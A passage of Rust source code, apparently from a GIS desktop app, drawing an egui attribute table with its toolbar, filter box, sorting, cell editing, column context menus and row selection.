    ui.painter().rect_filled(hr, 0.0, t.pane_header);
    ui.painter().line_segment([egui::pos2(hr.min.x, hr.min.y), egui::pos2(hr.max.x, hr.min.y)], Stroke::new(1.0, t.border_strong));
    let mut header_ui =
        ui.new_child(egui::UiBuilder::new().max_rect(hr.shrink2(vec2(10.0, 4.0))).layout(egui::Layout::left_to_right(egui::Align::Center)));
    {
        let ui = &mut header_ui;
        // Close stays at the end in sight; the rest scrolls sideways where the view is
        // narrower than the toolbar.
        ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
            if ui.add(egui::Button::new(tl!("×")).frame(false)).on_hover_text(tl!("Close table")).clicked() {
                app.session.table_layer = None;
                app.session.table_standalone = None;
                drop_editing(app);
            }
            // Detach, or in its window Attach, the way back, stays in sight by Close, outside the
            // toolbar's scrolling row: the window is never so narrow that Attach can't show.
            detach_button(app, ui, in_window);
            ui.with_layout(egui::Layout::left_to_right(egui::Align::Center), |ui| {
                crate::widgets::scrolling_row(ui, "table_toolbar", |ui| {
                    let (r, _) = ui.allocate_exact_size(vec2(18.0, 18.0), Sense::hover());
                    icons::paint(ui.painter(), r, "table", t.icon, t.accent);
                    ui.label(egui::RichText::new(crate::i18n::shaped(&title)).font(semibold(13.0)));
                    ui.label(
                        egui::RichText::new(crate::i18n::fmt(
                            "{n} of {total} selected",
                            &[("n", &selected_n.to_string()), ("total", &total_n.to_string())],
                        ))
                        .size(11.5)
                        .color(t.text_dim),
                    );
                    if hidden_n > 0
                        && ui
                            .add(egui::Button::new(
                                egui::RichText::new(crate::i18n::fmt("Hidden columns: {n}", &[("n", &hidden_n.to_string())]))
                                    .size(11.5)
                                    .color(t.accent),
                            ))
                            .on_hover_text(tl!("Show All Columns"))
                            .clicked()
                    {
                        show_all = true;
                    }
                    ui.add_space(10.0);
                    let was_selected_only = app.table.views.get(&key).is_some_and(|view| view.selected_only);
                    // The table's layer, even when another layer is active in Layers.
                    if is_layer && let Some(lid) = layer_id {
                        small(
                            ui,
                            app,
                            "select_attr",
                            "Select By Attributes",
                            "Select rows with a SQL expression.",
                            "ui.dialog",
                            json!({"name": "selectByAttributes", "layer": lid}),
                            false,
                        );
                        small(ui, app, "zoom_sel", "", "Zoom to selection", "select.zoomTo", Value::Null, false);
                        let switch = json!({"layer": lid});
                        let why = app.session.why_blocked("select.switch", &switch);
                        small_for(ui, app, "select", "", "Switch selection", "select.switch", switch, why);
                        small(ui, app, "clear_sel", "", "Clear selection", "select.clear", Value::Null, false);
                        let why = layer_delete_refusal(app, lid);
                        if small_for_clicked(ui, app, "delete", "", "Delete selected rows", "edit.delete", &Value::Null, why) {
                            delete_layer_rows(app, lid);
                        }
                        let add_field = json!({"name": "addField", "layer": lid});
                        let why = app.session.why_blocked("edit.addField", &add_field);
                        small_for(ui, app, "field", "", "Add field", "ui.dialog", add_field, why);
                        let calculate = json!({"name": "calculateField", "layer": lid});
                        let why = app.session.why_blocked("edit.calculateField", &calculate);
                        small_for(ui, app, "calculate", "", "Calculate field", "ui.dialog", calculate, why);
                        small(
                            ui,
                            app,
                            "calc_geom",
                            "",
                            "Calculate Geometry",
                            "ui.dialog",
                            json!({"name": "calculateGeometry", "layer": lid}),
                            false,
                        );
                        ui.add_space(6.0);
                        let view = app.table.views.entry(key).or_default();
                        ui.checkbox(&mut view.selected_only, egui::RichText::new(tl!("Selected only")).size(11.5));
                    } else if let ViewKey::Table(id) = key {
                        // A standalone table: rows and fields, judged as the commands judge them.
                        let add_row = json!({"table": id});
                        let why = app.session.why_blocked("edit.addFeature", &add_row);
                        small_for(ui, app, "new", "", "Add row", "edit.addFeature", add_row, why);
                        // Its selection is the table view's own: cleared here, deleted by number.
                        let selected =
                            app.session.project.table(id).is_some_and(|tb| !table_rows(&app.table.table_selection, tb).is_empty());
                        let none = (!selected).then_some("nothing is selected");
                        if small_local(ui, app, "clear_sel", "Clear selection", none.is_none(), none) {
                            app.table.table_selection.remove(&id);
                        }
                        // Judged by the table alone, which is all its conditions read; the
                        // rows, as many as the table has, go into the command only when
                        // clicked, not on every frame the button is drawn.
                        let delete = json!({"table": id});
                        let why = none.or_else(|| rows_moving(app, id)).or_else(|| app.session.why_blocked("edit.delete", &delete));
                        if small_for_clicked(ui, app, "delete", "", "Delete selected rows", "edit.delete", &delete, why) {
                            delete_picked_rows(app, id);
                        }
                        small(ui, app, "field", "", "Add field", "ui.dialog", json!({"name": "addField", "table": id}), false);
                        small(
                            ui,
                            app,
                            "calculate",
                            "",
                            "Calculate field",
                            "ui.dialog",
                            json!({"name": "calculateField", "table": id}),
                            false,
                        );
                        ui.add_space(6.0);
                        let view = app.table.views.entry(key).or_default();
                        ui.checkbox(&mut view.selected_only, egui::RichText::new(tl!("Selected only")).size(11.5));
                        ui.add_space(6.0);
                    }
                    let view = app.table.views.entry(key).or_default();
                    // The Layers pane's filter box, in an outline of its own among the buttons:
                    // Escape clears it and keeps the cursor, an empty box lets the cursor go,
                    // and the ✕ clears it.
                    let filter_box = egui::Frame::NONE
                        .fill(t.input)
                        .stroke(Stroke::new(1.0, t.input_border))
                        .corner_radius(egui::CornerRadius::same(4))
                        .inner_margin(egui::Margin::symmetric(6, 0))
                        .show(ui, |ui| {
                            ui.allocate_ui(vec2(160.0, 22.0), |ui| {
                                // By the table, as the box keeps what Ctrl+Z brings back by its id.
                                ui.push_id(("table_filter", key, table_instance), |ui| {
                                    crate::widgets::search_field(ui, &mut view.filter, tl!("Filter rows…"))
                                })
                                .inner
                            })
                            .inner
                        })
                        .inner;
                    // Only what the user did to the filter scrolls the toolbar, not a count
                    // changed by a row clicked or the map moved.
                    let reveal = filter_box.changed() || (view.selected_only && !was_selected_only);
                    shown_count(app, ui, t, layer_id, key, &filter_box, reveal);
                });
            });
        });
    }
    if let Some(said) = RowOrder::failure(&mut app.table.row_order, &mut app.table.sort) {
        app.session.notify(said, true);
    }
    // A sort off the frame that landed shows from this frame; one still running wakes the window
    // to look again.
    #[cfg(not(target_arch = "wasm32"))]
    {
        let failed = source(&app.session, &app.table.table_selection, layer_id, key).and_then(|(ds, _)| {
            // Rows sorted by a column since hidden aren't put back in that order by Cancel.
            if let (Some(view), Some(order)) = (app.table.views.get(&key), app.table.row_order.as_mut())
                && order.sorted.as_ref().is_some_and(|sorted| sorted.iter().any(|&(c, _)| view.is_hidden(&ds.fields, c)))
            {
                order.sorted = None;
            }
            // Nor is a sort Cancel put back this frame, before the column was hidden.
            if let Some(view) = app.table.views.get(&key) {
                app.table.sort.retain(|&(c, _)| !view.is_hidden(&ds.fields, c));
            }
            // Not while a gesture on the rows shown is under way, so it acts on the rows it began
            // on: a press, a drag or a release this frame, the wait for a double-click's second
            // click, a key pressed, or a cell being edited. The window looks again meanwhile.
            let delay = ui.ctx().options(|o| o.input_options.max_double_click_delay);
            let gesture = ui.input(|i| {
                i.pointer.any_pressed()
                    || i.pointer.any_down()
                    || i.pointer.any_released()
                    || f64::from(i.pointer.time_since_last_click()) < delay
                    || !i.keys_down.is_empty()
                    || i.events.iter().any(|e| matches!(e, egui::Event::Key { .. } | egui::Event::Text(_)))
            });
            if gesture || app.table.editing.is_some() {
                return None;
            }
            RowOrder::land(&mut app.table.row_order, ds, &mut app.table.sort)
        });
        if let Some(said) = failed {
            app.session.notify(said, true);
        }
    }
    // The grid borrows the data source (the toolbar's commands may have changed it) until
    // the frame's commands are resolved to what they need, below.
    let streamed = is_layer && layer_id.and_then(|id| app.session.map().layer(id)).is_some_and(|l| l.is_streamed());
    let Some((ds, selection)) = source(&app.session, &app.table.table_selection, layer_id, key) else {
        if let Some(tab) = app.table.tab.take() {
            notify_unwritten(app, &stranded_text(&tab.typed), Unwritten::NoNextCell);
        }
        return;
    };
    let (filter, selected_only) = app.table.views.get(&key).map_or(("", false), |view| (view.filter.as_str(), view.selected_only));
    let rows = RowOrder::displayed(&mut app.table.row_order, ds, &app.table.sort, filter, selected_only.then_some(selection));
    let row_count = rows.map_or(ds.features.len(), <[usize]>::len);
    let table = cursor::Shown { view: key, table_instance, ds, rows, columns: &shown };
    if app.table.current.as_mut().is_some_and(|c| !c.follow(&table)) {
        app.table.current = None;
    }
    // Text typed after a Tab that had no next cell to go to.
    let mut stranded = String::new();
    // Text typed for a box another cell's replaced before it was drawn.
    let mut replaced = String::new();
    // Tab's value is kept by now: the next cell opens in the rows as they are with it. A row the
    // filter now leaves out ends the editing.
    if let Some(tab) = app.table.tab.take() {
        let matched = tab.view == key && tab.table_instance == table_instance && app.table.editing.is_none();
        let next = if matched {
            let from = app.table.current.as_mut().filter(|c| c.fid() == tab.fid).and_then(|c| c.editable(&table));
            from.filter(|from| from.2 == tab.col).and_then(|from| table.beside(from, tab.back))
        } else {
            None
        };
        // (Nothing is being edited, so there is no earlier value for this to keep.)
        if let Some(next) = next
            && table.open_editor(next, &mut app.table.editing, &mut Vec::new(), None, &mut replaced)
        {
            app.table.current = app.table.current.as_mut().and_then(|c| c.place(&table)).and_then(|at| table.cell(at, Some(next.2)));
            app.table.reveal = true;
            if let Some(e) = app.table.editing.as_mut() {
                (e.early, e.typed) = (Some(Early::All), tab.typed);
            }
        } else {
            // What was typed after it has no cell to go into.
            stranded = stranded_text(&tab.typed);
            if matched {
                ui.memory_mut(|m| {
                    if let Some(id) = m.focused() {
                        m.surrender_focus(id);
                    }
                });
            }
        }
        ui.ctx().request_repaint();
    }
    // A value saved in the background can re-sort the rows under the cell being typed in.
    if let Some(e) = app.table.editing.as_mut().filter(|e| e.view == key) {
        let place = app.table.current.as_mut().filter(|c| c.fid() == e.fid).and_then(|c| c.place(&table));
        if e.place.is_some() && place.is_some() && e.place != place && !e.focus {
            let id = egui::Id::unique(("table_cell", key, e.fid, e.col));
            // Only while the cell box itself holds the keyboard focus (app Ctrl/Cmd shortcuts have
            // already run in `chrome::shortcuts` / `window_shortcuts` before `contents`).
            if ui.memory(|m| m.has_focus(id)) {
                app.table.reveal = true;
                // The rows are scrolled to it only by the next frame, so the box may not be drawn in
                // this one: it takes the focus again when it is, with what is typed until then.
                e.focus = true;
                e.waited = 0;
                let selected = egui::text_edit::TextEditState::load(ui.ctx(), id).and_then(|state| state.cursor.char_range());
                e.early = Some(Early::Kept(selected));
                e.typed = ui.input_mut(|i| take_typing(&mut i.events));
            }
        }
        // Moved again while still waiting to be drawn: it is scrolled to where it went.
        if e.focus && e.early.is_some() && e.place.is_some() && place.is_some() && e.place != place {
            app.table.reveal = true;
        }
        e.place = place.or(e.place);
    }
    let mark = app.table.current.as_ref().and_then(|c| c.mark(ds));
    // The place and field of the current cell, when this frame is to scroll to it.
    let reveal = std::mem::take(&mut app.table.reveal)
        .then(|| app.table.current.as_mut().and_then(|c| c.place(&table).zip(c.mark(ds)).map(|(at, (_, field))| (at, field))))
        .flatten();
    let added = app.table.reveal_field.take().filter(|(view, _)| *view == key).and_then(|(_, name)| ds.field_index(&name));
    // Sideways, the column's header is scrolled to: it is drawn wherever the rows are, and
    // the rows' own scroll area keeps what is asked inside it.
    let reveal_column = |ui: &Ui, field: Option<usize>| {
        if reveal.is_some_and(|(_, f)| f == field) || added.is_some_and(|f| field == Some(f)) {
            ui.scroll_to_rect_animation(ui.max_rect(), None, egui::style::ScrollAnimation::none());
        }
    };
    // The range's start, as this frame began: a click this frame moves it for the next one.
    if app.table.anchor.as_ref().is_some_and(|a| !a.fits(key, table_instance, ds)) {
        app.table.anchor = None;
    }
    let anchor = app.table.anchor.as_ref();
    // A row is in the selection: a layer's isn't kept sorted, a standalone table's is.
    let is_selected = |row: &usize| if is_layer { selection.contains(row) } else { selection.binary_search(row).is_ok() };
    // What a click on the row shown at `shown` (`row` in the data) asks of the selection:
    // the rows to select, how, and the row it leaves as the range's anchor. Shift takes the
    // anchor and every row shown between it and the click (a range over the rows on screen,
    // so a sort or a filter keeps to what is seen), and it adds to what is selected (Shift
    // never takes a row out; Ctrl and Cmd toggle one).
    let clicked_rows = |mods: egui::Modifiers, shown: usize, row: usize| -> (Vec<usize>, &'static str, Option<Anchor>) {
        if mods.shift
            && let Some(from) = anchor.and_then(|a| a.place(rows, row_count))
        {
            let (lo, hi) = if from <= shown { (from, shown) } else { (shown, from) };
            let hi = hi.min(row_count.saturating_sub(1));
            let picked: Vec<usize> = (lo..=hi).filter_map(|p| rows.map_or(Some(p), |rows| rows.get(p).copied())).collect();
            return (picked, "add", None);
        }
        // Shift without a shown anchor acts as a plain click, even when Ctrl/Cmd is also held.
        let mode = if !mods.shift && mods.command { if is_selected(&row) { "remove" } else { "add" } } else { "new" };
        // Every row the Selected only view shows is already selected, so a plain click has
        // nothing to pick: it leaves the selection as it is, keeping the other rows in the
        // view and this one where the second click of a double-click finds it (#5547).
        let picked = if selected_only && mode == "new" { Vec::new() } else { vec![row] };
        // This row becomes the anchor: Ctrl or Cmd too, so a Shift range that follows starts
        // from the row last clicked rather than from an older one.
        (picked, mode, Anchor::new(key, table_instance, ds, row))
    };
    // The place and field of the cell clicked.
    let mut pressed: Option<(usize, Option<usize>)> = None;
    let mut clicked: Option<(Vec<usize>, &'static str, Option<Anchor>)> = None;
    let mut commits: Vec<cursor::Commit> = Vec::new();
    // Whether the cell being typed in was laid out (its row scrolled into view).
    let mut drawn = false;
    let mut cancel: Option<(u64, usize)> = None;
    // Tab pressed in the cell being typed in, and that row's place among those shown.
    let mut tabbed: Option<(usize, Tab)> = None;
    let mut sort_click: Option<usize> = None;
    let mut column_action: Option<(usize, ColumnAction)> = None;
    // A text field to convert to dates ("date") or date-times ("datetime").
    let mut convert: Option<(usize, &str)> = None;
    // A field to show the statistics of.
    let mut statistics: Option<usize> = None;
    // A field to delete.
    let mut delete_field: Option<usize> = None;
    // A column to start renaming; and the rename box closed: with the field and the name
    // typed, or `None` when Escape left it as it was.
    let mut rename_column: Option<usize> = None;
    let mut time_zone: Option<(usize, Option<rustgis_engine::data::Zone>)> = None;
    let mut renamed: Option<Option<(String, String)>> = None;
    // A cell double-clicked in a column whose name finds another field.
    let mut by_other_name = false;
    // The row right-clicked, or whose menu is open.
    let mut menu_row: Option<rowmenu::RowAt> = None;
    // Whether the widths egui_extras has may be other columns', so that it is given the view's. Not
    // in every pass: what a drag does to a width is read in the next one, which would undo it.
    let place = ui.scope_id();
    let stale = app.table.laid_out.as_ref().is_none_or(|(at, view, was)| *at != place || *view != key || *was != columns);
    // Each table scrolls by itself: another one shown starts at its first row and column. By the
    // project too, as another one's standalone tables have the same ids.
    let scroll = (key, app.session.opened);
    let area = egui::ScrollArea::horizontal().id_salt(scroll).show(ui, |ui| {
        // The table's width on screen.
        let view = ui.clip_rect().x_range();
        let mut tb = TableBuilder::new(ui)
            .id_salt(scroll)
            .striped(true)
            .resizable(true)
            .sense(Sense::click())
            .cell_layout(egui::Layout::left_to_right(egui::Align::Center));
        for (field, width) in &columns {
            let column = Column::initial(*width);
            tb = tb.column(if field.is_none() { column.at_least(54.0) } else { column.at_least(50.0).clip(true) });
        }
        if stale {
            tb.reset();
        }
        if let Some((at, _)) = reveal {
            tb = tb.scroll_to_row(at, None).animate_scrolling(false);
        }
        // Fills the pane however small the table: the wheel scrolls only within it (#5677), and the
        // sideways bar sits at its foot, not on the last row (#5675).
        tb.min_scrolled_height(0.0)
            .auto_shrink(false)
            .header(24.0, |mut h| {
                h.col(|ui| {
                    reveal_column(ui, None);
                    // Headers aren't selectable text, which a Shift-click would highlight.
                    let name = egui::RichText::new(tl!("Feature ID")).font(semibold(11.5)).color(t.text_dim);
                    ui.add(egui::Label::new(name).selectable(false))
                        .on_hover_text(tl!("Feature identifier, not a dataset field or a row position."));
                });
                for &i in &shown {
                    h.col(|ui| {
                        reveal_column(ui, Some(i));
                        let Some(fd) = ds.fields.get(i) else { return };
                        if let Some(r) = app.table.renaming.as_mut().filter(|r| r.view == key && r.col == i) {
                            // Hinted with the field's name (a screen reader says what it renames).
                            let mut edit = egui::TextEdit::singleline(&mut r.text)
                                .hint_text(fd.name.as_str())
                                .font(semibold(11.5))
                                .desired_width(f32::INFINITY)
                                .show(ui);
                            // Opened with the name selected, so typing replaces it.
                            if std::mem::take(&mut r.focus) {
                                edit.response.response.request_focus();
                                let end = edit.galley.text().chars().count();
                                let all = egui::text::CCursorRange::two(egui::text::CCursor::new(0), egui::text::CCursor::new(end));
                                edit.state.cursor.set_char_range(Some(all));
                                edit.state.store(ui.ctx(), edit.response.id);
                            }
                            let te = edit.response.response;
                            if te.has_focus() {
                                app.table.focus_pass = Some(pass);
                            }
                            if te.lost_focus() {
                                let escaped = ui.input(|i| i.key_pressed(egui::Key::Escape));
                                renamed = Some((!escaped).then(|| (r.name.clone(), r.text.clone())));
                            }
                            return;
                        }
                        let arrow = sort_mark(&app.table.sort, i);
                        let r = ui.add(
                            egui::Label::new(egui::RichText::new(format!("{}{arrow}", fd.display())).font(semibold(11.5)))
                                .selectable(false)
                                .sense(Sense::click()),
                        );
                        let r = r.on_hover_text(match &fd.alias {
                            // The field's own name, which expressions read it by.
                            Some(alias) => crate::i18n::fmt(
                                "{alias}: field {field} ({type}) · click to sort, Shift-click to add to the sort, right-click for columns",
                                &[("alias", alias), ("field", &fd.name), ("type", tl_raw!(fd.ty.label()))],
                            ),
                            None => crate::i18n::fmt(
                                "{field} ({type}) · click to sort, Shift-click to add to the sort, right-click for columns",
                                &[("field", &fd.name), ("type", tl_raw!(fd.ty.label()))],
                            ),
                        });
                        if r.clicked() {
                            sort_click = Some(i);
                        }
                        r.context_menu(|ui| {
                            if ui.button(tl!("Hide Column")).clicked() {
                                column_action = Some((i, ColumnAction::Hide));
                                ui.close();
                            }
                            let can = |left| app.table.views.get(&key).is_some_and(|v| v.neighbour(&ds.fields, i, left).is_some());
                            if ui.add_enabled(can(true), egui::Button::new(tl!("Move Left"))).clicked() {
                                column_action = Some((i, ColumnAction::Left));
                                ui.close();
                            }
                            if ui.add_enabled(can(false), egui::Button::new(tl!("Move Right"))).clicked() {
                                column_action = Some((i, ColumnAction::Right));
                                ui.close();
                            }
                            // Found by the field's name, as Convert and Delete are.
                            if ui
                                .add_enabled(!streamed && ds.field_index(&fd.name) == Some(i), egui::Button::new(tl!("Rename Column…")))
                                .on_hover_text(tl!("Show the column by another name; the field keeps its own."))
                                .on_disabled_hover_text(if streamed {
                                    tl!("Load All Features before renaming a column.")
                                } else {
                                    shadowed()
                                })
                                .clicked()
                            {
                                rename_column = Some(i);
                                ui.close();
                            }
                            ui.separator();
                            if ui.add_enabled(hidden_n > 0, egui::Button::new(tl!("Show All Columns"))).clicked() {
                                show_all = true;
                                ui.close();
                            }
                            if is_layer {
                                ui.separator();
                                if ui.button(tl!("Statistics…")).clicked() {
                                    statistics = Some(i);
                                    ui.close();
                                }
                            }
                            // The edit commands find a field by name, ignoring case: a
                            // column whose name finds another one isn't changed by name.
                            let named = ds.field_index(&fd.name) == Some(i);
                            if fd.ty == rustgis_engine::data::FieldType::Text {
                                ui.separator();
                                if ui
                                    .add_enabled(named, egui::Button::new(tl!("Convert to Date")))
                                    .on_disabled_hover_text(shadowed())
                                    .clicked()
                                {
                                    convert = Some((i, "date"));
                                    ui.close();
                                }
                                if ui
                                    .add_enabled(named, egui::Button::new(tl!("Convert to Date and Time")))
                                    .on_disabled_hover_text(shadowed())
                                    .clicked()
                                {
                                    convert = Some((i, "datetime"));
                                    ui.close();
                                }
                            }
                            // Changes no value, so a layer read in place takes it too.
                            if fd.ty == rustgis_engine::data::FieldType::DateTime && named {
                                ui.separator();
                                use rustgis_engine::data::Zone;
                                let rows = 1 + Zone::all().count();
                                crate::widgets::filter_submenu(ui, tl!("Time Zone"), crate::widgets::FilterOf::Other, rows, |ui, list| {
                                    let own = rustgis_engine::cmd::edit::system_time_zone();
                                    let all = own.into_iter().chain(Zone::all().filter(|z| Some(*z) != own)).map(Some);
                                    for zone in std::iter::once(None).chain(all) {
                                        let name = zone.map_or_else(|| tl!("Not set (UTC)"), Zone::name);
                                        // `new york` finds `America/New_York`.
                                        if !list.keeps(&name.replace('_', " ")) && !list.keeps(name) {
                                            continue;
                                        }
                                        if ui.selectable_label(fd.zone == zone, name).clicked() {
                                            time_zone = (fd.zone != zone).then_some((i, zone));
                                            ui.close();
                                        }
                                    }
                                })
                                .on_hover_text(tl!(
                                    "The zone of the date-times without one, read where they have to be one moment. The values stay as written."
                                ));
                            }
                            ui.separator();
                            // A layer read in place refuses the edit, as it does Rename Column.
                            if ui
                                .add_enabled(!streamed && named, egui::Button::new(tl!("Delete Field")))
                                .on_disabled_hover_text(if streamed {
                                    tl!("Load All Features before deleting a field.")
                                } else {
                                    shadowed()
                                })
                                .clicked()
                            {
                                delete_field = Some(i);
                                ui.close();
                            }
                        });
                    });
                }
            })
            .body(|body| {
                // As an edge dragged or double-clicked in the last pass left them.
                for ((_, width), now) in columns.iter_mut().zip(body.widths()) {
                    *width = *now;
                }
                body.rows(22.0, row_count, |mut row| {
                    let r = match rows {
                        Some(rows) => {
                            let Some(&index) = rows.get(row.index()) else { return };
                            index
                        }
                        None => row.index(),
                    };
                    // A table's selection is sorted and once each (`select_table_rows`, Select All): found by
                    // halving, not by a scan per row and frame. A layer's isn't kept sorted.
                    let sel = if is_layer { selection.contains(&r) } else { selection.binary_search(&r).is_ok() };
                    row.set_selected(sel);
                    let oid = ds.features.row(r).map(|f| f.id()).unwrap_or(0);
                    // The row's cells and the text in them, one response for its menu,
                    // and the cell right-clicked.
                    let mut over: Option<egui::Response> = None;
                    let mut right: Option<usize> = None;
                    let at = row.index();
                    let mut take = |cell: egui::Response, text: Option<egui::Response>, col: Option<usize>| {
                        let cell = match text {
                            Some(text) => cell | text,
                            None => cell,
                        };
                        if cell.secondary_clicked() {
                            right = col;
                        }
                        if cell.clicked() || cell.secondary_clicked() {
                            pressed = Some((at, col));
                        }
                        match over.as_mut() {
                            Some(o) => *o |= cell,
                            None => over = Some(cell),
                        }
                    };
                    let mut text = None;
                    let (_, cell) = row.col(|ui| {
                        // On the selection's bar the dim colour is hard to read (#5409).
                        let ink = if sel { t.text } else { t.text_dim };
                        text = Some(ui.label(egui::RichText::new(oid.to_string()).size(11.5).color(ink)));
                        if mark == Some((r, None)) {
                            cursor::outline(ui, t, view);
                        }
                    });
                    take(cell, text, None);
                    for &c in &shown {
                        let mut text = None;
                        let editing = app.table.editing.as_ref().is_some_and(|e| e.fid == oid && e.col == c);
                        let (_, cell) = row.col(|ui| {
                            if editing {
                                if let Some(e) = app.table.editing.as_mut() {
                                    drawn = true;
                                    // Named for its field (a screen reader says what it edits; an empty cell shows it).
                                    let name = ds.fields.get(c).map(|f| f.name.as_str()).unwrap_or_default();
                                    let id = egui::Id::unique(("table_cell", key, oid, c));
                                    // Opened by Tab, or moved with its row, the box takes the focus before
                                    // it is drawn, for what has been typed to go into it.
                                    let mut just_focused = false;
                                    if e.focus
                                        && let Some(early) = e.early.take()
                                    {
                                        just_focused = true;
                                        e.focus = false;
                                        ui.memory_mut(|m| m.request_focus(id));
                                        let (mut state, selected) = match early {
                                            Early::All => {
                                                let all = egui::text::CCursorRange::two(
                                                    egui::text::CCursor::new(0),
                                                    egui::text::CCursor::new(e.text.chars().count()),
                                                );
                                                (egui::text_edit::TextEditState::default(), Some(all))
                                            }
                                            Early::Kept(range) => {
                                                (egui::text_edit::TextEditState::load(ui.ctx(), id).unwrap_or_default(), range)
                                            }
                                        };
                                        state.cursor.set_char_range(selected);
                                        state.store(ui.ctx(), id);
                                        let mut typed = std::mem::take(&mut e.typed);
                                        ui.input_mut(|i| {
                                            typed.append(&mut i.events);
                                            i.events = typed;
                                        });
                                    }
                                    // Tab is taken here, before the box and egui's own focus moving.
                                    let tab = ui.memory(|m| m.has_focus(id)).then(|| ui.input_mut(|i| take_tab(&mut i.events))).flatten();
                                    let before = (!e.touched).then(|| e.text.clone());
                                    // The same text typed over itself leaves it as it was.
                                    let typing = ui.input(|i| {
                                        i.events.iter().any(|ev| {
                                            use egui::accesskit::Action::{ReplaceSelectedText, SetValue};
                                            match ev {
                                                egui::Event::Text(_)
                                                | egui::Event::Paste(_)
                                                | egui::Event::Ime(egui::ImeEvent::Commit(_)) => true,
                                                // Text set by a screen reader or another assistive tool.
                                                egui::Event::AccessKitActionRequest(r) => {
                                                    matches!(r.action, SetValue | ReplaceSelectedText)
                                                }
                                                _ => false,
                                            }
                                        })
                                    });
                                    let te = ui.add(
                                        egui::TextEdit::singleline(&mut e.text)
                                            .id(id)
                                            .lock_focus(true)
                                            .hint_text(name)
                                            .text_color(t.text)
                                            .desired_width(f32::INFINITY),
                                    );
                                    // `changed` alone won't do: a Delete or Backspace with nothing
                                    // to remove reports it too.
                                    e.touched |= before.is_some_and(|before| before != e.text || (typing && te.changed()));
                                    if std::mem::take(&mut e.focus) {
                                        te.request_focus();
                                    }
                                    if te.has_focus() {
                                        app.table.focus_pass = Some(pass);
                                    }
                                    // Enter, Tab or a click elsewhere keeps the value; Escape
                                    // leaves the cell as it was (the shortcuts leave it to the
                                    // cell, see `had_focus`).
                                    // In the frame it takes the focus early, egui doesn't report it
                                    // lost: an Enter or Escape typed ahead is read here.
                                    let left_at_once = just_focused && (!te.has_focus() || ui.input(|i| i.key_pressed(egui::Key::Escape)));
                                    if left_at_once {
                                        te.surrender_focus();
                                    }
                                    if let Some((back, typed)) = tab {
                                        commits.push((oid, c, e.text.clone(), e.opened_with()));
                                        tabbed = Some((at, Tab { view: key, table_instance, fid: oid, col: c, back, typed }));
                                    } else if te.lost_focus() || left_at_once {
                                        if ui.input(|i| i.key_pressed(egui::Key::Escape)) {
                                            cancel = Some((oid, c));
                                        } else {
                                            commits.push((oid, c, e.text.clone(), e.opened_with()));
                                        }
                                    }
                                }
                            } else {
                                let v = ds.value(r, c);
                                // A picture (a photo's thumbnail) is named, not spelled out.
                                let picture = matches!(v, ValueRef::Text(s) if crate::mapview::is_picture(s));
                                let shown = if picture { tl!("picture").to_string() } else { v.to_string() };
                                let txt = egui::RichText::new(shown).size(11.5);
                                // Coloured here, as egui draws a selected row's text in the accent, hard to read on the selection's bar (#5409).
                                let txt = if matches!(v, ValueRef::Null) || picture {
                                    txt.color(t.text_disabled).italics()
                                } else {
                                    txt.color(t.text)
                                };
                                let resp = ui.add(egui::Label::new(txt).sense(Sense::click()).truncate());
                                if resp.clicked() && !resp.double_clicked() {
                                    clicked = Some(clicked_rows(ui.input(|i| i.modifiers), at, r));
                                }
                                text = Some(resp);
                                if mark == Some((r, Some(c))) {
                                    cursor::outline(ui, t, view);
                                }
                            }
                        });
                        // A double-click opens the editor from anywhere in the cell, not only on its text.
                        let double_clicked = cell.double_clicked() || text.as_ref().is_some_and(|t| t.double_clicked());
                        take(cell, text, Some(c));
                        if double_clicked && !editing {
                            by_other_name |= !table.open_editor((r, oid, c), &mut app.table.editing, &mut commits, cancel, &mut replaced);
                        }
                    }
                    if row.response().clicked() {
                        clicked = Some(clicked_rows(row.response().ctx.input(|i| i.modifiers), at, r));
                    }
                    // A right-click wins over another row's menu, still open this frame.
                    if let Some(resp) = over
                        && (resp.secondary_clicked() || (menu_row.is_none() && resp.context_menu_opened()))
                    {
                        menu_row = Some(rowmenu::RowAt { resp, row: r, fid: oid, col: right });
                    }
                });
            })
    });
    // Outside the sideways scroll, so it stays in sight under a wide table's column names.
    if row_count == 0 && !ds.features.is_empty() {
        // The table fills the pane: drawn where its rows would be.
        let body = area.inner_rect.with_min_y(area.inner.inner_rect.top() + 12.0);
        ui.scope_builder(egui::UiBuilder::new().max_rect(body), |ui| {
            ui.vertical_centered(|ui| ui.label(egui::RichText::new(tl!("No rows to show")).color(t.text_dim)))
        });
    }
    // The frame's click, then its keys: a cell clicked and a key pressed in one frame act
    // in that order. What they change shows on the next frame.
    if let Some((at, field)) = pressed {
        app.table.current = table.cell(at, field);
        ui.ctx().request_repaint();
    }
    for pressed_key in keys {
        if pressed_key == egui::Key::Enter {
            let Some(at) = app.table.current.as_mut().and_then(|c| c.editable(&table)) else { continue };
            // Pressed again before the editor was drawn (its row is being scrolled to):
            // it stays as it is.
            if !app.table.editing.as_ref().is_some_and(|e| e.fid == at.1 && e.col == at.2) {
                by_other_name |= !table.open_editor(at, &mut app.table.editing, &mut commits, cancel, &mut replaced);
            }
        } else if let Some(next) = table.step(app.table.current.as_mut(), pressed_key) {
            app.table.current = Some(next);
        } else {
            continue;
        }
        app.table.reveal = true;
        ui.ctx().request_repaint();
        // What was pressed after the Enter that opened a cell is not the table's.
        if pressed_key == egui::Key::Enter {
            break;
        }
    }
    if let Some(i) = sort_click {
        click_sort(&mut app.table.sort, i, ui.input(|input| input.modifiers.shift));
    }
    if let Some(view) = app.table.views.get_mut(&key) {
        for (field, width) in &columns {
            if *width == starting_width(field) {
                view.widths.remove(field);
            } else {
                view.widths.insert(field.clone(), *width);
            }
        }
        match column_action {
            Some((i, ColumnAction::Hide)) => {
                view.hide(&ds.fields, i);
                // Rows aren't left ordered by a column that can't be seen.
                app.table.sort.retain(|&(c, _)| c != i);
            }
            Some((i, ColumnAction::Left)) => view.shift(&ds.fields, i, true),
            Some((i, ColumnAction::Right)) => view.shift(&ds.fields, i, false),
            None => {}
        }
        if show_all {
            view.show_all();
        }
    }
    // The cell Tab left is the current one.
    let left = tabbed.as_ref().and_then(|(at, tab)| table.cell(*at, Some(tab.col)));
    app.table.laid_out = (!ui.is_sizing_pass()).then_some((place, key, columns));
    // A cell scrolled out of view loses the focus unseen: kept, as a click elsewhere (left
    // as it was on Escape).
    if !drawn
        && let Some(e) = app.table.editing.take_if(|e| !e.focus)
        && !(had_focus(&app.table, pass) && ui.input(|i| i.key_pressed(egui::Key::Escape)))
    {
        let was = e.opened_with();
        commits.push((e.fid, e.col, e.text, was));
    }
    if left.is_some() {
        app.table.current = left;
    }
